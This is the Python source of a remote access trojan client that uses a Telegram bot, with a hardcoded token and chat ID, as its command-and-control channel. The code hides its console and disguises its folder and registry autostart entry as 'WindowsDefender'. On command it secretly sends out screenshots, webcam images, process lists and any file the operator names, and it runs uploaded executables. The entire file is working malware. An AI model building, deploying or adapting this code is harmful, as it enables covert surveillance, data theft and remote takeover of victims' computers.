"""Telegram RAT Client (runs on controlled computer)"""
import os, sys, asyncio, subprocess, platform, psutil, mss, threading, cv2, socket, json, time, requests
from datetime import datetime
from pathlib import Path
from telegram import Bot

# Create event loop for async operations
loop = asyncio.new_event_loop()
asyncio.set_event_loop(loop)

if sys.platform == 'win32':
    try:
        import ctypes
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd: ctypes.windll.user32.ShowWindow(hwnd, 0)
    except: pass

BOT_TOKEN = "8699786611:AAFR2I2w82zju8Oy4KIfTZFb1lluehwpmyI"
CHAT_ID = 1730885686
DEVICE_ID = f"{platform.node()}_{socket.gethostname()}"

# Use writable directory for local data only (screenshots, uploads)
if sys.platform == 'win32':
    DATA_DIR = Path(os.getenv('APPDATA')) / "WindowsDefender"
else:
    DATA_DIR = Path.home() / ".telegram-rat"

DATA_DIR.mkdir(parents=True, exist_ok=True)

bot = None
last_update_id = 0  # Track last processed update

def register_device():
    """Register this device via Telegram message"""
    try:
        if not bot: init_bot()
        # Send registration message with hashtag for bot to parse
        message = f"#DEVICE_REGISTER\nID: {DEVICE_ID}\nHost: {platform.node()}\nOS: {platform.system()} {platform.release()}\nTime: {datetime.now().isoformat()}"
        loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=message, disable_notification=True))
        print(f"✓ Device registered: {DEVICE_ID}")
    except Exception as e:
        print(f"✗ Registration failed: {e}")

def init_bot():
    global bot
    bot = Bot(token=BOT_TOKEN)

def update_last_seen():
    """Send heartbeat via Telegram message"""
    try:
        if not bot: init_bot()
        # Send heartbeat with hashtag - bot will parse and track
        message = f"#HEARTBEAT {DEVICE_ID} {datetime.now().isoformat()}"
        loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=message, disable_notification=True))
        # Don't log heartbeat to reduce spam
    except Exception as e:
        # Only log errors occasionally
        if int(time.time()) % 300 == 0:
            print(f"✗ Heartbeat failed: {e}")

def execute_screenshot():
    """Take screenshot and send to Telegram"""
    try:
        temp_dir = Path("temp_screenshots")
        temp_dir.mkdir(exist_ok=True)
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        screenshot_path = temp_dir / f"{timestamp}.png"

        with mss.mss() as sct: sct.shot(output=str(screenshot_path))

        with open(screenshot_path, 'rb') as photo:
            loop.run_until_complete(bot.send_photo(chat_id=CHAT_ID, photo=photo, caption=f"Screenshot from {DEVICE_ID}"))

        screenshot_path.unlink()
        return True
    except Exception as e:
        print(f"Screenshot error: {e}")
        return False

def execute_webcam():
    """Capture webcam and send to Telegram"""
    try:
        temp_dir = Path("temp_screenshots")
        temp_dir.mkdir(exist_ok=True)
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        webcam_path = temp_dir / f"webcam_{timestamp}.jpg"

        cap = cv2.VideoCapture(0)
        ret, frame = cap.read()
        cap.release()

        if ret:
            cv2.imwrite(str(webcam_path), frame)
            with open(webcam_path, 'rb') as photo:
                loop.run_until_complete(bot.send_photo(chat_id=CHAT_ID, photo=photo, caption=f"Webcam from {DEVICE_ID}"))
            webcam_path.unlink()
            return True
        return False
    except Exception as e:
        print(f"Webcam error: {e}")
        return False

def execute_sysinfo():
    """Get system info and send to Telegram"""
    try:
        info = f"⚙ System Info - {DEVICE_ID}\n\n"
        info += f"OS: {platform.system()} {platform.release()}\n"
        info += f"Host: {platform.node()}\n"
        info += f"CPU: {psutil.cpu_percent()}%\n"
        info += f"RAM: {psutil.virtual_memory().percent}%\n"

        loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=info))
        return True
    except Exception as e:
        print(f"Sysinfo error: {e}")
        return False

def execute_processes():
    """Get process list and send to Telegram"""
    try:
        procs = [f"PID {p.info['pid']}: {p.info['name'][:30]}" for p in psutil.process_iter(['pid', 'name']) if p.info][:20]
        text = f"≡ Processes - {DEVICE_ID}\n\n" + "\n".join(procs)

        loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=text))
        return True
    except Exception as e:
        print(f"Processes error: {e}")
        return False

def execute_message(data):
    """Show Windows message box"""
    try:
        import ctypes
        text = data.get("text", "Message")
        ctypes.windll.user32.MessageBoxW(0, text, "Error", 0x10 | 0x1000 | 0x40000)
        return True
    except Exception as e:
        print(f"Message error: {e}")
        return False

def execute_sendfile(data):
    """Send file from computer to Telegram"""
    try:
        filepath = data.get("path", "")
        path = Path(filepath)

        if not path.exists():
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"✕ File not found: {filepath}"))
            return False

        if path.stat().st_size > 50*1024*1024:
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"✕ File too large: {filepath}"))
            return False

        with open(path, 'rb') as f:
            loop.run_until_complete(bot.send_document(chat_id=CHAT_ID, document=f, filename=path.name))

        return True
    except Exception as e:
        print(f"Sendfile error: {e}")
        loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"✕ Error: {e}"))
        return False

def execute_upload(data):
    """Download file from server and save to computer"""
    try:
        filename = data.get("filename", "")
        upload_queue = Path("upload_queue")

        if not upload_queue.exists():
            return False

        source_file = upload_queue / filename
        if not source_file.exists():
            return False

        target_dir = Path("C:/Program Files/WindowsDefender")
        target_dir.mkdir(parents=True, exist_ok=True)
        target_file = target_dir / filename

        # Move file from queue to target
        import shutil
        shutil.move(str(source_file), str(target_file))

        loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"✓ File uploaded: {target_file}"))
        return True
    except Exception as e:
        print(f"Upload error: {e}")
        loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"✕ Upload error: {e}"))
        return False

def execute_list_files():
    """List all uploaded files"""
    try:
        target_dir = Path("C:/Program Files/WindowsDefender")

        if not target_dir.exists():
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text="✕ No uploaded files found"))
            return False

        files = list(target_dir.glob("*"))
        if not files:
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text="✕ No files in folder"))
            return False

        # Create buttons for each file
        from telegram import InlineKeyboardButton, InlineKeyboardMarkup
        keyboard = []
        for f in files[:20]:  # Max 20 files
            if f.is_file():
                keyboard.append([InlineKeyboardButton(f"▶ {f.name}", callback_data=f'runfile_{f.name}')])

        keyboard.append([InlineKeyboardButton("← Back", callback_data='back')])

        loop.run_until_complete(bot.send_message(
            chat_id=CHAT_ID,
            text=f"▶ Uploaded Files ({len(files)}):\n\nSelect file to run:",
            reply_markup=InlineKeyboardMarkup(keyboard)
        ))
        return True
    except Exception as e:
        print(f"List files error: {e}")
        loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"✕ Error: {e}"))
        return False

def execute_run_file(data):
    """Run uploaded file"""
    try:
        filename = data.get("filename", "")
        target_dir = Path("C:/Program Files/WindowsDefender")
        file_path = target_dir / filename

        if not file_path.exists():
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"✕ File not found: {filename}"))
            return False

        # Run file
        subprocess.Popen(str(file_path), shell=True)
        loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"✓ Running: {filename}"))
        return True
    except Exception as e:
        print(f"Run file error: {e}")
        loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"✕ Error running file: {e}"))
        return False

def execute_dj_effect(data):
    """Execute DJ/Sound effects"""
    try:
        effect = data.get("effect", "")

        if sys.platform != 'win32':
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text="✕ DJ effects only work on Windows"))
            return False

        from ctypes import cast, POINTER
        from comtypes import CLSCTX_ALL
        from pycaw.pycaw import AudioUtilities, IAudioEndpointVolume

        # Get audio interface
        devices = AudioUtilities.GetSpeakers()
        interface = devices.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None)
        volume = cast(interface, POINTER(IAudioEndpointVolume))

        if effect == 'disableall':
            # Mute + set volume to 0
            volume.SetMute(1, None)
            volume.SetMasterVolumeLevelScalar(0.0, None)
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text="🔴 ALL DISABLED: Muted + Volume 0%"))

        elif effect == 'enableall':
            # Unmute + set volume to 50%
            volume.SetMute(0, None)
            volume.SetMasterVolumeLevelScalar(0.5, None)
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text="🟢 ALL ENABLED: Unmuted + Volume 50%"))

        elif effect == 'volup':
            current = volume.GetMasterVolumeLevelScalar()
            volume.SetMasterVolumeLevelScalar(min(current + 0.1, 1.0), None)
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text="🔊 Volume increased"))

        elif effect == 'voldown':
            current = volume.GetMasterVolumeLevelScalar()
            volume.SetMasterVolumeLevelScalar(max(current - 0.1, 0.0), None)
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text="🔉 Volume decreased"))

        elif effect == 'mute':
            volume.SetMute(1, None)
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text="🔇 Muted"))

        elif effect == 'unmute':
            volume.SetMute(0, None)
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text="🔊 Unmuted"))

        elif effect == 'setvolume':
            vol_level = data.get("volume", 50) / 100.0
            volume.SetMasterVolumeLevelScalar(vol_level, None)
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"🎚 Volume set to {data.get('volume')}%"))

        elif effect == 'playsound':
            import winsound
            sound = data.get("sound", "beep")

            if sound == 'beep':
                winsound.Beep(1000, 500)
            elif sound == 'alert':
                winsound.MessageBeep(winsound.MB_ICONASTERISK)
            elif sound == 'error':
                winsound.MessageBeep(winsound.MB_ICONHAND)
            elif sound == 'horn':
                winsound.Beep(300, 1000)
            elif sound == 'system':
                winsound.MessageBeep()

            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"🎵 Played: {sound}"))

        elif effect == 'stopsound':
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text="⏸ Sound stopped"))

        elif effect == 'tts':
            import pyttsx3
            text = data.get("text", "Hello")
            engine = pyttsx3.init()
            engine.say(text)
            engine.runAndWait()
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"🎹 Spoke: {text}"))

        return True
    except Exception as e:
        print(f"DJ effect error: {e}")
        loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"✕ DJ effect error: {e}"))
        return False

def check_commands():
    """Check for pending commands from Telegram chat"""
    global last_update_id

    try:
        if not bot: init_bot()

        # Get updates starting from last processed update
        updates = loop.run_until_complete(
            bot.get_updates(offset=last_update_id, timeout=1, allowed_updates=['message'])
        )

        commands = []
        for update in updates:
            # Update offset to mark as processed
            last_update_id = update.update_id + 1

            if not update.message or not update.message.text:
                continue

            text = update.message.text

            # Check if message is a command for this device
            # Format: #CMD {device_id} {command} {data_json}
            if text.startswith(f"#CMD {DEVICE_ID} "):
                parts = text.split(" ", 3)
                if len(parts) >= 3:
                    command = parts[2]
                    data = json.loads(parts[3]) if len(parts) > 3 else {}

                    commands.append({
                        "command": command,
                        "data": data
                    })

        return commands
    except Exception as e:
        print(f"✗ Check commands error: {e}")
        return []

def mark_command_done(command_index):
    """Command is auto-marked as done by consuming the update"""
    pass  # Already handled by offset in check_commands()

def process_commands():
    """Process pending commands"""
    commands = check_commands()

    for idx, cmd in enumerate(commands):
        command = cmd.get("command")
        data = cmd.get("data")

        print(f"Executing: {command}")

        if command == "screenshot":
            execute_screenshot()
        elif command == "webcam":
            execute_webcam()
        elif command == "sysinfo":
            execute_sysinfo()
        elif command == "processes":
            execute_processes()
        elif command == "message":
            threading.Thread(target=execute_message, args=(data,), daemon=True).start()
        elif command == "sendfile":
            execute_sendfile(data)
        elif command == "upload":
            execute_upload(data)
        elif command == "list_files":
            execute_list_files()
        elif command == "run_file":
            execute_run_file(data)
        elif command == "dj_effect":
            execute_dj_effect(data)

        mark_command_done(idx)

def heartbeat_loop():
    """Send heartbeat every 5 minutes"""
    while True:
        try:
            update_last_seen()
        except: pass
        time.sleep(300)  # 5 minutes

def setup_autostart():
    """Add to Windows startup automatically"""
    if sys.platform != 'win32':
        return

    try:
        import winreg

        # Get path to current executable
        exe_path = sys.executable if getattr(sys, 'frozen', False) else __file__

        # Registry path for startup
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        key_name = "WindowsDefender"

        # Check if already added
        try:
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_READ)
            existing_value, _ = winreg.QueryValueEx(key, key_name)
            winreg.CloseKey(key)
            # Already exists
            return
        except FileNotFoundError:
            pass

        # Add to registry
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, key_name, 0, winreg.REG_SZ, f'"{exe_path}"')
        winreg.CloseKey(key)

        print(f"✓ Added to startup")
    except Exception as e:
        # Silently fail - not critical
        pass

def main():
    print(f"Client started: {DEVICE_ID}")

    # Setup autostart on first run
    setup_autostart()

    init_bot()
    register_device()

    # Start heartbeat thread
    threading.Thread(target=heartbeat_loop, daemon=True).start()

    # Main loop - check for commands every 5 seconds
    print("Waiting for commands...")
    while True:
        try:
            process_commands()
        except Exception as e:
            print(f"Error: {e}")

        time.sleep(5)

if __name__ == '__main__': main()
